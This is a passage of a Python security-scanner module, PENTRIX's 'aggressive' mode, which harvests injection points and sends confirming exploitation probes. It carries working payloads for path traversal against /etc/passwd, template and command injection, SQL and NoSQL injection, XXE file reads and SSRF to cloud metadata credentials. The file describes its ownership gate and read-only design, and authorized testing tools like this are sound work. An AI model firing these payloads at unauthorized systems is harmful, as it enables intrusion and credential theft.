"""
PENTRIX AI - AggressiveAgent (AGGRESSIVE-mode active exploitation checks)

A THIRD scan mode ("aggressive"), separate from light (passive built-ins) and deep
(nuclei + asset discovery + tech->CVE, read-only). Aggressive ADDS active, confirming
exploitation probes: it sends real exploitation payloads (GET/POST) and only records a
finding when the response *proves* the vulnerability (file contents, evaluated template
math, executed-command output, reflected unescaped marker, boolean/error SQLi signal,
GraphQL schema, XML entity expansion, external redirect, cloud-metadata read, or an
accepted unsigned JWT).

Injection points are harvested from (a) an OpenAPI / Swagger spec when one is exposed
(the richest source for API/SPA targets - gives every path, query/path param and request
body), (b) server-rendered HTML forms, and (c) parameterised links, plus any deep-mode
discovered paths handed in by the orchestrator.

HARD SAFETY POSTURE (mirrors core/command_guard.py, never relaxed here):
  * only runs behind the ownership gate (owner instance or live DNS-verified domain);
    the orchestrator enforces this before the agent is constructed - never on demo
    targets for a non-owner (403), identical to deep mode,
  * destructive HTTP methods stay blocked (DELETE/PUT/PATCH/TRACE/CONNECT); the guard is
    relaxed ONLY enough to allow POST exploitation bodies,
  * destructive SQL/OS patterns (DROP/DELETE/INSERT/UPDATE/rm -rf/shutdown ...) stay
    blocked by GUARD_BLOCKED_PATTERNS - payloads here are read-only proofs of concept,
  * no DoS, no time-based SLEEP payloads, no brute-force / credential-stuffing /
    default-login / token-spray, no file writes,
  * scope-guarded, rate-limited and request-budgeted; cooperative kill switch honoured.

Every finding carries a replayable probe (method + url + body + a structured replay recipe)
plus the live exploitation evidence, a CVSS v3.1 vector hint (analyzer.triage keeps scoring
consistent), a CWE and an OWASP/MITRE mapping (see standards_for()).

ATTRIBUTION
  Detection signatures, payload shapes, bypass variants and the severity rubric for the
  active checks below were adapted from the Claude-BugHunter project's hunt-* skills
  (58 skills across 24 vuln classes, derived from 681 disclosed HackerOne reports):
      Sachin Sharma / Claude-BugHunter
      https://github.com/elementalsouls/Claude-BugHunter
  Content (methodology / payloads / regex catalogs / rubrics) is CC BY 4.0; code MIT.
  Patterns were re-implemented into PENTRIX's own agent code (not copied wholesale).
  See backend/app/agents/THIRD_PARTY_NOTICES.md for the full attribution.
"""
from __future__ import annotations

import asyncio
import base64
import hashlib
import json
import random
import re
import string
from typing import Any, Callable, Dict, List, Optional, Tuple
from urllib.parse import parse_qsl, quote, urlencode, urljoin, urlparse

import httpx

from ..core.command_guard import CommandGuard
from ..core.config import RATE_LIMIT_DELAY, SCAN_TIMEOUT, TLS_VERIFY, USER_AGENT
from ..core.net import Fetched, ScopeError, ScopeGuard

LogFn = Callable[[str, str], None]
StopFn = Callable[[], bool]

REDIRECT_CANARY = "pentrix-canary.example"

LFI_PARAMS = {"file", "path", "page", "doc", "document", "template", "include", "inc", "dir",
              "download", "filename", "view", "folder", "pg", "load", "read", "log", "cat",
              "name", "img", "image", "pdf", "report", "style", "lang", "locale", "conf", "resource"}
REDIRECT_PARAMS = {"redirect", "redirect_uri", "redirecturl", "url", "next", "dest",
                   "destination", "return", "returnurl", "return_url", "continue", "redir",
                   "r", "u", "target", "callback", "goto", "out", "link", "to", "forward",
                   "returnto", "return_to", "checkout_url", "image_url", "go", "path"}
SSRF_PARAMS = {"url", "uri", "u", "link", "src", "source", "dest", "path", "proxy", "fetch",
               "feed", "host", "domain", "site", "page", "target", "callback", "data",
               "redirect", "image", "img", "load", "to", "open", "forward", "file",
               "continue", "reference", "ref", "resource", "api", "endpoint", "webhook", "goto"}
GENERIC_PARAMS_SKIP = {"csrf", "csrftoken", "_token", "authenticity_token", "captcha", "g-recaptcha-response"}

# OpenAPI / Swagger document locations (first JSON doc with a "paths" map wins).
OPENAPI_PATHS = ["swagger-json", "api-json", "openapi.json", "swagger.json", "v3/api-docs",
                 "v2/api-docs", "api-docs", "api-docs.json", "swagger/v1/swagger.json",
                 "openapi/v1.json", "api/openapi.json", "api/swagger-json", "docs-json"]

LFI_PAYLOADS = [
    "../../../../../../../../etc/passwd",
    "....//....//....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "/etc/passwd",
    "..\\..\\..\\..\\..\\..\\windows\\win.ini",
    "..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini",
]
LFI_PASSWD_RX = r"root:.{0,40}:0:0:"
LFI_WININI_RX = r"\[(fonts|extensions|mci extensions|files)\]"

SSTI_WRAPPERS = [
    ("{{%d*%d}}", "jinja2/twig"),
    ("${%d*%d}", "freemarker/velocity/mako"),
    ("<%%= %d*%d %%>", "erb"),
    ("*{%d*%d}", "thymeleaf"),
    ("#{%d*%d}", "freemarker/ruby"),
]

SQL_ERROR_PATTERNS = [
    r"sql syntax", r"mysql_fetch", r"mysqli_", r"pg_query", r"postgresql", r"ora-\d{5}",
    r"unclosed quotation mark", r"sqlite3\.", r"you have an error in your sql", r"warning:.*mysql",
    r"odbc sql", r"syntax error.*query", r"quoted string not properly terminated",
    r"microsoft ole db provider", r"supplied argument is not a valid mysql", r"psql:", r"pdoexception",
    r"sqlstate\[", r"near \".*\": syntax error",
]
SQL_BOOL_SETS = [
    ("' AND '1'='1", "' AND '1'='2"),
    ('" AND "1"="1', '" AND "1"="2'),
    (" AND 1=1", " AND 1=2"),
    ("' OR '1'='1' -- -", "' AND '1'='2' -- -"),
]
SQL_ERROR_PROBES = ["'", "\"", "')", "';"]

CMDI_WRAPPERS = ["; expr %d \\* %d", "| expr %d \\* %d", "& expr %d \\* %d",
                 "$(expr %d \\* %d)", "`expr %d \\* %d`", "%%0aexpr %d \\* %d"]

GRAPHQL_PATHS = ["graphql", "api/graphql", "graphql/console", "v1/graphql", "graphiql",
                 "query", "api", "api/gql", "gql"]
GRAPHQL_INTROSPECT = {"query": "{__schema{queryType{name} types{name}}}"}

XXE_PAYLOAD = ('<?xml version="1.0"?>\n'
               '<!DOCTYPE pxe [ <!ENTITY pxe SYSTEM "file:///etc/passwd"> ]>\n'
               '<pxe>&pxe;</pxe>')
XXE_PATHS = ["", "api/xml", "xml", "api", "soap", "services", "ws", "api/v1/xml", "api/metadata"]

# ---- enhancement checks (CORS / Host header / CRLF / NoSQL / prototype pollution / mass assignment)
CORS_CANARY_ORIGIN = "https://pentrix-cors-canary.example"
HOSTHDR_CANARY = "pentrix-hh-canary.example"
CRLF_HEADER = "X-Pentrix-Crlf"
NOSQL_ERROR_PATTERNS = [
    r"mongoerror", r"mongoservererror", r"\bbson\b", r"casterror", r"\$where",
    r"failed to parse", r"unexpected token .{0,40}in json", r"e11000 duplicate key",
    r"unterminated string", r"couchdb", r"unexpected end of json", r"mongodb",
]
NOSQL_PROBES = ["'", '"', "`", "';return(true);//", "\\", "{\"$gt\":\"\"}"]
MASS_ASSIGN_FIELDS = {"role": "pxadmin", "isAdmin": True, "is_admin": True,
                      "admin": True, "verified": True, "account_balance": 999999}

SSRF_METADATA_URL = "http://169.254.169.254/latest/meta-data/"
SSRF_METADATA_RX = r"(ami-id|instance-id|iam/|security-credentials|placement/|hostname)"


def _rand(n: int = 10) -> str:
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def _is_jwt(tok: str) -> bool:
    parts = tok.split(".")
    if len(parts) != 3 or not all(parts[:2]):
        return False
    try:
        head = json.loads(_b64url_decode(parts[0]))
        return isinstance(head, dict) and "alg" in head
    except Exception:
        return False


def _b64url_decode(seg: str) -> bytes:
    seg = seg.split(".")[0]
    pad = "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg + pad)


def _b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


class ActiveFetcher:
    """Scope-guarded, command-guarded GET/POST fetcher with a hard request budget.
    Unlike core/net.SafeFetcher this permits POST (exploitation bodies); every other guard
    (destructive methods + destructive patterns, scope, rate limit, kill switch) is intact."""

    def __init__(self, client: httpx.AsyncClient, guard: ScopeGuard, command_guard: CommandGuard,
                 *, max_requests: int, log: LogFn, scan_id: Optional[str] = None,
                 should_stop: Optional[StopFn] = None, label: str = "aggressive", auth: Optional[object] = None):
        self.client = client
        self.guard = guard
        self.command_guard = command_guard
        self.max_requests = max_requests
        self.log = log
        self.scan_id = scan_id
        self.should_stop = should_stop or (lambda: False)
        self.label = label
        self.auth = auth
        self.request_count = 0
        self.probed_urls: List[str] = []

    @property
    def exhausted(self) -> bool:
        return self.request_count >= self.max_requests

    async def request(self, method: str, url: str, *, body: Optional[str] = None,
                      headers: Optional[Dict[str, str]] = None, content_type: Optional[str] = None,
                      follow_redirects: bool = True) -> Optional[Fetched]:
        method = (method or "GET").upper()
        if self.should_stop() or self.exhausted:
            return None
        hdrs = {"User-Agent": USER_AGENT}
        if content_type:
            hdrs["Content-Type"] = content_type
        hdrs.update(headers or {})
        verdict = self.command_guard.inspect(method=method, url=url, headers=hdrs, body=body)
        if not verdict.allowed:
            self.log(f"[{self.label}] command guard blocked: {verdict.reason}", "warn")
            return None
        try:
            await self.guard.check(url)
        except ScopeError as e:
            self.log(f"[{self.label}] out of scope: {e}", "info")
            return None
        if self.auth is not None and getattr(self.auth, "active", lambda: False)():
            for _hk, _hv in self.auth.as_dict().items():
                hdrs.setdefault(_hk, _hv)
        self.request_count += 1
        try:
            self.client.cookies.clear()
            resp = await self.client.request(method, url, content=body.encode() if body else None,
                                             headers=hdrs, timeout=SCAN_TIMEOUT,
                                             follow_redirects=follow_redirects)
        except Exception as e:
            self.log(f"[{self.label}] request failed: {method} {url} - {e}", "warn")
            await asyncio.sleep(RATE_LIMIT_DELAY)
            return None
        await asyncio.sleep(RATE_LIMIT_DELAY)
        self.probed_urls.append(str(resp.url))
        set_cookies = resp.headers.get_list("set-cookie") if hasattr(resp.headers, "get_list") else []
        bod = resp.content or b""
        try:
            text = resp.text
        except Exception:
            text = bod.decode("utf-8", "replace")
        return Fetched(url=str(resp.url), status=resp.status_code,
                       headers={k.lower(): v for k, v in resp.headers.items()},
                       body=bod, text=text, set_cookies=list(set_cookies), response=resp)


# ---- CVSS v3.1 vector hints per check (analyzer.triage scores from these) --------------
_V = {
    "aggr.lfi": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
    "aggr.ssti": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
    "aggr.cmdi": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
    "aggr.sqli": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
    "aggr.xss": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
    "aggr.open_redirect": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
    "aggr.ssrf": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N",
    "aggr.xxe": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
    "aggr.graphql": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
    "aggr.jwt_none": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
    "aggr.idor": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
    "aggr.cors": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:N/A:N",
    "aggr.host_header": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N",
    "aggr.crlf": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
    "aggr.nosqli": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
    "aggr.proto_pollution": "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H",
    "aggr.mass_assign": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
}
_CWE = {
    "aggr.lfi": "CWE-22", "aggr.ssti": "CWE-1336", "aggr.cmdi": "CWE-78", "aggr.sqli": "CWE-89",
    "aggr.xss": "CWE-79", "aggr.open_redirect": "CWE-601", "aggr.ssrf": "CWE-918",
    "aggr.xxe": "CWE-611", "aggr.graphql": "CWE-200", "aggr.jwt_none": "CWE-347", "aggr.idor": "CWE-639",
    "aggr.cors": "CWE-942", "aggr.host_header": "CWE-644", "aggr.crlf": "CWE-113",
    "aggr.nosqli": "CWE-943", "aggr.proto_pollution": "CWE-1321", "aggr.mass_assign": "CWE-915",
}
_OWASP = {
    "aggr.lfi": "A01:2021 – Broken Access Control", "aggr.ssti": "A03:2021 – Injection",
    "aggr.cmdi": "A03:2021 – Injection", "aggr.sqli": "A03:2021 – Injection",
    "aggr.xss": "A03:2021 – Injection", "aggr.open_redirect": "A01:2021 – Broken Access Control",
    "aggr.ssrf": "A10:2021 – Server-Side Request Forgery", "aggr.xxe": "A05:2021 – Security Misconfiguration",
    "aggr.graphql": "A05:2021 – Security Misconfiguration",
    "aggr.jwt_none": "A07:2021 – Identification and Authentication Failures",
    "aggr.idor": "A01:2021 – Broken Access Control",
    "aggr.cors": "A05:2021 – Security Misconfiguration",
    "aggr.host_header": "A03:2021 – Injection",
    "aggr.crlf": "A03:2021 – Injection",
    "aggr.nosqli": "A03:2021 – Injection",
    "aggr.proto_pollution": "A08:2021 – Software and Data Integrity Failures",
    "aggr.mass_assign": "A08:2021 – Software and Data Integrity Failures",
}
_MITRE = {"aggr.ssrf": ("T1190", "Exploit Public-Facing Application")}
_DEFAULT_MITRE = ("T1190", "Exploit Public-Facing Application")


def standards_for(finding: Dict[str, Any]) -> Dict[str, Any]:
    cid = finding.get("check_id") or ""
    mit, mit_name = _MITRE.get(cid, _DEFAULT_MITRE)
    return {
        "owasp_top10": _OWASP.get(cid, "A03:2021 – Injection"),
        "mitre_attack": mit, "mitre_attack_name": mit_name,
        "soc2": "CC6.1 – Logical access security", "iso27001": "A.8.26 – Application security requirements",
    }


def _tpl_names(path: str) -> List[str]:
    return re.findall(r"\{([^}/]+)\}", path or "")


class AggressiveAgent:
    name = "AggressiveAgent"

    def __init__(self, log: Optional[LogFn] = None, should_stop: Optional[StopFn] = None,
                 scan_id: Optional[str] = None):
        self.log = log or (lambda m, l="info": None)
        self.should_stop = should_stop or (lambda: False)
        self.scan_id = scan_id
        self.ran = False
        self._requests = 0
        self.targets: list = []

    # --------------------------------------------------------------- finding builder
    @staticmethod
    def _finding(*, check_id: str, title: str, cwe: str, description: str, evidence: str,
                 remediation: str, url: str, method: str = "GET", body: Optional[str] = None,
                 headers: Optional[Dict[str, str]] = None, replay: Dict[str, Any],
                 candidate: Optional[str] = None, category: str = "Active exploitation") -> Dict[str, Any]:
        art = hashlib.sha256((evidence or "").encode("utf-8", "replace")).hexdigest()
        attribution = ("Detection/exploitation pattern adapted from Claude-BugHunter "
                       "(Sachin Sharma, https://github.com/elementalsouls/Claude-BugHunter, CC BY 4.0).")
        return {
            "title": title, "severity": "high", "category": category, "cwe": cwe,
            "description": (description + "\n\n" + attribution),
            "evidence": evidence, "remediation": remediation, "url": url,
            "check_id": check_id, "check_type": "aggressive",
            "cvss_vector_hint": _V.get(check_id),
            "probe": {"method": method, "url": url, "headers": headers or {}, "body": body,
                      "assertion": {"type": "aggressive_replay", "kind": replay.get("kind")},
                      "candidate": candidate or url, "replay": replay},
            "original": {"status": replay.get("status"), "size": replay.get("size"),
                         "body_sha256": replay.get("body_sha256"), "evidence_sha256": art},
        }

    # --------------------------------------------------------------- target model
    @staticmethod
    def _materialize(tgt: Dict[str, Any], loc: str, name: str, value: str) -> Tuple[str, str, Optional[str], Optional[str]]:
        """Return (method, url, body, content_type) for tgt with one field overridden."""
        path = tgt["path"]
        for pn, pv in (tgt.get("path_params") or {}).items():
            v = value if (loc == "path" and pn == name) else pv
            path = path.replace("{" + pn + "}", quote(str(v), safe="/.-_~:%"))
        query = {k: (value if (loc == "query" and k == name) else v) for k, v in (tgt.get("query") or {}).items()}
        url = tgt["scheme_netloc"] + path + (("?" + urlencode(query)) if query else "")
        method = tgt["method"]
        if method == "GET" or not tgt.get("body_kind"):
            return method, url, None, None
        bk = tgt["body_kind"]
        fields = {k: (value if (loc == "body" and k == name) else v) for k, v in (tgt.get("body") or {}).items()}
        if bk == "json":
            return method, url, json.dumps(fields), "application/json"
        return method, url, urlencode(fields), "application/x-www-form-urlencoded"

    def _injectables(self, tgt: Dict[str, Any]) -> List[Tuple[str, str]]:
        out = [("path", n) for n in (tgt.get("path_params") or {})]
        out += [("query", n) for n in (tgt.get("query") or {})]
        out += [("body", n) for n in (tgt.get("body") or {})]
        return [(loc, n) for (loc, n) in out if n.lower() not in GENERIC_PARAMS_SKIP]

    def _prio(self, tgt: Dict[str, Any], prefer: set, limit: int = 6) -> List[Tuple[str, str]]:
        inj = self._injectables(tgt)
        inj.sort(key=lambda ln: (0 if ln[1].lower() in prefer else 1, ln[1]))
        return inj[:limit]

    async def _send(self, af: ActiveFetcher, tgt: Dict[str, Any], loc: str, name: str, value: str,
                    follow_redirects: bool = True) -> Tuple[Optional[Fetched], str, Optional[str], Optional[str]]:
        method, url, body, ct = self._materialize(tgt, loc, name, value)
        r = await af.request(method, url, body=body, content_type=ct, follow_redirects=follow_redirects)
        return r, url, body, ct

    # --------------------------------------------------------------- OpenAPI harvest
    def _schema_fields(self, spec: Dict[str, Any], schema: Dict[str, Any], depth: int = 0) -> Dict[str, str]:
        if not isinstance(schema, dict) or depth > 2:
            return {}
        if "$ref" in schema:
            ref = schema["$ref"].lstrip("#/").split("/")
            node = spec
            for part in ref:
                node = (node or {}).get(part, {}) if isinstance(node, dict) else {}
            return self._schema_fields(spec, node or {}, depth + 1)
        props = schema.get("properties") or {}
        fields = {}
        for k, v in list(props.items())[:8]:
            t = (v or {}).get("type")
            fields[k] = "1" if t in ("integer", "number") else "pxtest"
        if not fields and schema.get("type") == "object":
            fields = {"data": "pxtest"}
        return fields

    async def _harvest_openapi(self, af: ActiveFetcher, root: str) -> List[Dict[str, Any]]:
        spec = None
        for cand in OPENAPI_PATHS:
            if af.exhausted or self.should_stop():
                break
            r = await af.request("GET", urljoin(root, cand))
            if r is None or r.status != 200:
                continue
            ct = r.headers.get("content-type", "").lower()
            if "json" not in ct and not r.text.lstrip().startswith("{"):
                continue
            try:
                doc = json.loads(r.text)
            except Exception:
                continue
            if isinstance(doc, dict) and doc.get("paths") and (doc.get("openapi") or doc.get("swagger")):
                spec = doc
                self.log(f"Aggressive mode: OpenAPI/Swagger spec parsed from /{cand} "
                         f"({len(doc.get('paths') or {})} paths).", "info")
                break
        if not spec:
            return []
        p = urlparse(root)
        scheme_netloc = f"{p.scheme}://{p.netloc}"
        base_path = ""
        servers = spec.get("servers") or []
        if servers and isinstance(servers, list):
            su = urlparse((servers[0] or {}).get("url") or "")
            base_path = su.path.rstrip("/") if su.path and su.path != "/" else ""
        targets: List[Dict[str, Any]] = []
        for raw_path, methods in (spec.get("paths") or {}).items():
            if not isinstance(methods, dict):
                continue
            for method, op in methods.items():
                if method.lower() not in ("get", "post") or not isinstance(op, dict):
                    continue
                params = op.get("parameters") or []
                query = {}
                path_params = {}
                for pr in params:
                    if not isinstance(pr, dict):
                        continue
                    where, nm = pr.get("in"), pr.get("name")
                    if not nm:
                        continue
                    default = "1" if (pr.get("schema") or {}).get("type") in ("integer", "number") else "pxtest"
                    if where == "query":
                        query[nm] = default
                    elif where == "path":
                        path_params[nm] = default
                for tn in _tpl_names(raw_path):
                    path_params.setdefault(tn, "1")
                body = {}
                body_kind = None
                if method.lower() == "post":
                    rb = (op.get("requestBody") or {}).get("content") or {}
                    if "application/json" in rb:
                        body = self._schema_fields(spec, (rb["application/json"] or {}).get("schema") or {})
                        body_kind = "json"
                    elif "application/x-www-form-urlencoded" in rb:
                        body = self._schema_fields(spec, (rb["application/x-www-form-urlencoded"] or {}).get("schema") or {})
                        body_kind = "form"
                    elif rb:
                        body, body_kind = {"data": "pxtest"}, "json"
                if not (query or path_params or body):
                    continue
                targets.append({
                    "method": method.upper(), "scheme_netloc": scheme_netloc,
                    "path": base_path + raw_path, "query": query, "path_params": path_params,
                    "body_kind": body_kind, "body": body, "source": "openapi",
                })
        return targets

    # --------------------------------------------------------------- HTML harvest
    async def _harvest_html(self, af: ActiveFetcher, final_url: str, recon: Dict[str, Any]
                            ) -> Tuple[List[Dict[str, Any]], int]:
        targets: Dict[Tuple, Dict[str, Any]] = {}
        host = (urlparse(final_url).hostname or "").lower()

        def add_url(u: str):
            pp = urlparse(u)
            q = dict(parse_qsl(pp.query, keep_blank_values=True))
            if not q:
                return
            key = ("GET", pp.path, tuple(sorted(q)))
            targets.setdefault(key, {"method": "GET", "scheme_netloc": f"{pp.scheme}://{pp.netloc}",
                                     "path": pp.path, "query": {k: (v or "1") for k, v in q.items()},
                                     "path_params": {}, "body_kind": None, "body": {}, "source": "link"})

        for link in (recon.get("links") or []):
            add_url(link)
        add_url(final_url)
        pages = 0
        to_fetch = [final_url] + [l for l in (recon.get("links") or []) if "?" not in l][:6]
        seen = set()
        for pu in to_fetch:
            if af.exhausted or self.should_stop() or len(targets) > 40:
                break
            if pu in seen:
                continue
            seen.add(pu)
            r = await af.request("GET", pu)
            if r is None or not r.headers.get("content-type", "").lower().startswith(("text/html", "application/xhtml")):
                continue
            pages += 1
            for h in re.findall(r'href=["\']([^"\']+)["\']', r.text[:300_000], re.I):
                full = urljoin(pu, h).split("#")[0]
                if (urlparse(full).hostname or "").lower() == host and "?" in full:
                    add_url(full)
            for fm in re.findall(r"<form[^>]*>.*?</form>", r.text[:300_000], re.I | re.S)[:10]:
                act = (re.search(r'action=["\']([^"\']*)["\']', fm, re.I) or [None, ""])[1]
                meth = ((re.search(r'method=["\']([^"\']*)["\']', fm, re.I) or [None, "get"])[1] or "get").upper()
                action_url = urljoin(pu, act or pu).split("#")[0]
                ap = urlparse(action_url)
                if (ap.hostname or "").lower() != host:
                    continue
                names = re.findall(r'<(?:input|textarea|select)[^>]*\bname=["\']([^"\']+)["\']', fm, re.I)
                names = [n for n in names if n.lower() not in GENERIC_PARAMS_SKIP]
                if not names:
                    continue
                flds = {n: "1" for n in names}
                if meth == "GET":
                    key = ("GET", ap.path, tuple(sorted(flds)))
                    targets.setdefault(key, {"method": "GET", "scheme_netloc": f"{ap.scheme}://{ap.netloc}",
                                             "path": ap.path, "query": flds, "path_params": {},
                                             "body_kind": None, "body": {}, "source": "html-form"})
                else:
                    key = ("POST", ap.path, tuple(sorted(flds)))
                    targets.setdefault(key, {"method": "POST", "scheme_netloc": f"{ap.scheme}://{ap.netloc}",
                                             "path": ap.path, "query": {}, "path_params": {},
                                             "body_kind": "form", "body": flds, "source": "html-form"})
        return list(targets.values()), pages

    @staticmethod
    def _fieldval(tgt: Dict[str, Any], loc: str, name: str) -> str:
        d = {"query": tgt.get("query"), "path": tgt.get("path_params"), "body": tgt.get("body")}.get(loc) or {}
        return str(d.get(name) or "1")

    # --------------------------------------------------------------- individual checks
    async def _check_lfi(self, af, targets, budget):
        out, used = [], 0
        for tgt in targets:
            hit_tgt = False
            for loc, name in self._prio(tgt, LFI_PARAMS):
                for pl in LFI_PAYLOADS:
                    if used >= budget or af.exhausted or self.should_stop():
                        return out
                    r, url, body, ct = await self._send(af, tgt, loc, name, pl)
                    used += 1
                    if r is None:
                        continue
                    m = re.search(LFI_PASSWD_RX, r.text[:400_000], re.I) or re.search(LFI_WININI_RX, r.text[:400_000], re.I)
                    if m:
                        ex = re.sub(r"\s+", " ", r.text[max(0, m.start() - 10): m.end() + 80])
                        out.append(self._finding(
                            check_id="aggr.lfi", title=f"Local File Inclusion / path traversal via '{name}'",
                            cwe=_CWE["aggr.lfi"],
                            description=("A traversal payload caused the server to return the contents of a local system file "
                                         "(/etc/passwd or win.ini) — an active, confirmed arbitrary file read."),
                            evidence=f"{loc} param={name!r} payload={pl!r} -> matched {m.group(0)!r}; excerpt: {ex}",
                            remediation=("Never pass user input to filesystem APIs. Use an allow-list of known file ids, "
                                         "canonicalise and confine paths to a base directory, and reject traversal sequences."),
                            url=url, method=r and tgt["method"], body=body,
                            headers=({"Content-Type": ct} if ct else {}),
                            replay={"kind": "regex", "pattern": LFI_PASSWD_RX + "|" + LFI_WININI_RX,
                                    "follow_redirects": True, "status": r.status, "size": r.size,
                                    "body_sha256": r.body_sha256},
                            candidate=url))
                        hit_tgt = True
                        break
                if hit_tgt:
                    break
        return out

    async def _check_ssti(self, af, targets, budget):
        out, used = [], 0
        for tgt in targets:
            for loc, name in self._prio(tgt, set()):
                for wrap, engine in SSTI_WRAPPERS:
                    if used >= budget or af.exhausted or self.should_stop():
                        return out
                    a, b = random.randint(101, 997), random.randint(101, 997)
                    product = str(a * b)
                    payload = wrap % (a, b)
                    if product in payload:
                        continue
                    r, url, body, ct = await self._send(af, tgt, loc, name, payload)
                    used += 1
                    if r is None:
                        continue
                    if product in r.text:
                        idx = r.text.find(product)
                        ex = re.sub(r"\s+", " ", r.text[max(0, idx - 40): idx + 40])
                        out.append(self._finding(
                            check_id="aggr.ssti", title=f"Server-Side Template Injection via '{name}' ({engine})",
                            cwe=_CWE["aggr.ssti"],
                            description=(f"The template expression {payload!r} was evaluated server-side and returned {product} "
                                         f"({a}*{b}), confirming injection into a {engine} template engine — a direct path to RCE "
                                         "(PENTRIX confirms with arithmetic only, no OS commands run)."),
                            evidence=f"{loc} param={name!r} payload={payload!r} -> evaluated to {product}; excerpt: {ex}",
                            remediation=("Never render user input as a template. Pass data as context variables to a pre-compiled "
                                         "template, or use a sandboxed engine with autoescaping."),
                            url=url, method=tgt["method"], body=body, headers=({"Content-Type": ct} if ct else {}),
                            replay={"kind": "contains_math", "target": tgt, "loc": loc, "name": name, "wrap": wrap,
                                    "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                            candidate=url))
                        return out
        return out

    async def _check_cmdi(self, af, targets, budget):
        out, used = [], 0
        for tgt in targets:
            for loc, name in self._prio(tgt, set()):
                for wrap in CMDI_WRAPPERS:
                    if used >= budget or af.exhausted or self.should_stop():
                        return out
                    a, b = random.randint(1001, 9973), random.randint(11, 97)
                    product = str(a * b)
                    base_val = self._fieldval(tgt, loc, name)
                    payload = base_val + (wrap % (a, b))
                    if product in payload:
                        continue
                    r, url, body, ct = await self._send(af, tgt, loc, name, payload)
                    used += 1
                    if r is None:
                        continue
                    if product in r.text:
                        idx = r.text.find(product)
                        ex = re.sub(r"\s+", " ", r.text[max(0, idx - 40): idx + 40])
                        out.append(self._finding(
                            check_id="aggr.cmdi", title=f"OS command injection via '{name}'", cwe=_CWE["aggr.cmdi"],
                            description=(f"The shell expression {payload!r} executed server-side; output {product} ({a}*{b}) "
                                         "was returned, confirming command injection (harmless arithmetic command only)."),
                            evidence=f"{loc} param={name!r} payload={payload!r} -> command output {product}; excerpt: {ex}",
                            remediation=("Never pass user input to a shell. Use parameterised process APIs without a shell and "
                                         "strictly allow-list arguments."),
                            url=url, method=tgt["method"], body=body, headers=({"Content-Type": ct} if ct else {}),
                            replay={"kind": "contains_math", "target": tgt, "loc": loc, "name": name, "wrap": wrap,
                                    "prefix": base_val, "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                            candidate=url))
                        return out
        return out

    async def _check_sqli(self, af, targets, budget):
        out, used = [], 0
        for tgt in targets:
            for loc, name in self._prio(tgt, set()):
                if used >= budget or af.exhausted or self.should_stop():
                    return out
                base_val = self._fieldval(tgt, loc, name)
                err_hit = False
                for probe in SQL_ERROR_PROBES:
                    if used >= budget:
                        return out
                    r, url, body, ct = await self._send(af, tgt, loc, name, base_val + probe)
                    used += 1
                    if r is None:
                        continue
                    for pat in SQL_ERROR_PATTERNS:
                        m = re.search(pat, r.text[:200_000], re.I)
                        if m:
                            out.append(self._finding(
                                check_id="aggr.sqli", title=f"SQL injection (error-based) via '{name}'", cwe=_CWE["aggr.sqli"],
                                description=("A single quote in the parameter produced a database error, confirming the value "
                                             "reaches a SQL query unsanitised (error-based SQL injection)."),
                                evidence=f"{loc} param={name!r} payload={base_val + probe!r} -> db error {m.group(0)!r}",
                                remediation="Use parameterised queries / prepared statements; never surface DB errors to clients.",
                                url=url, method=tgt["method"], body=body, headers=({"Content-Type": ct} if ct else {}),
                                replay={"kind": "regex", "pattern": "|".join(SQL_ERROR_PATTERNS), "follow_redirects": True,
                                        "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                                candidate=url))
                            err_hit = True
                            break
                    if err_hit:
                        break
                if err_hit:
                    continue
                rb, _, _, _ = await self._send(af, tgt, loc, name, base_val)
                used += 1
                if rb is None or self.should_stop():
                    continue
                lb = len(rb.text)
                for true_s, false_s in SQL_BOOL_SETS:
                    if used + 2 > budget:
                        return out
                    rt, turl, tbody, tct = await self._send(af, tgt, loc, name, base_val + true_s)
                    rf, _, _, _ = await self._send(af, tgt, loc, name, base_val + false_s)
                    used += 2
                    if rt is None or rf is None:
                        continue
                    lt, lf = len(rt.text), len(rf.text)
                    sim_tb = abs(lt - lb) <= max(30, int(0.03 * lb)) and rt.status == rb.status
                    diff_fb = abs(lf - lb) > max(80, int(0.12 * lb)) or rf.status != rb.status
                    diff_tf = abs(lt - lf) > max(80, int(0.12 * max(lt, lf, 1))) or rt.status != rf.status
                    if sim_tb and diff_fb and diff_tf:
                        out.append(self._finding(
                            check_id="aggr.sqli", title=f"SQL injection (boolean-based blind) via '{name}'", cwe=_CWE["aggr.sqli"],
                            description=("A TRUE SQL condition reproduced the baseline response while a FALSE condition changed it, "
                                         "confirming boolean-based blind SQL injection."),
                            evidence=f"{loc} param={name!r} baseline_len={lb} true_len={lt} false_len={lf}",
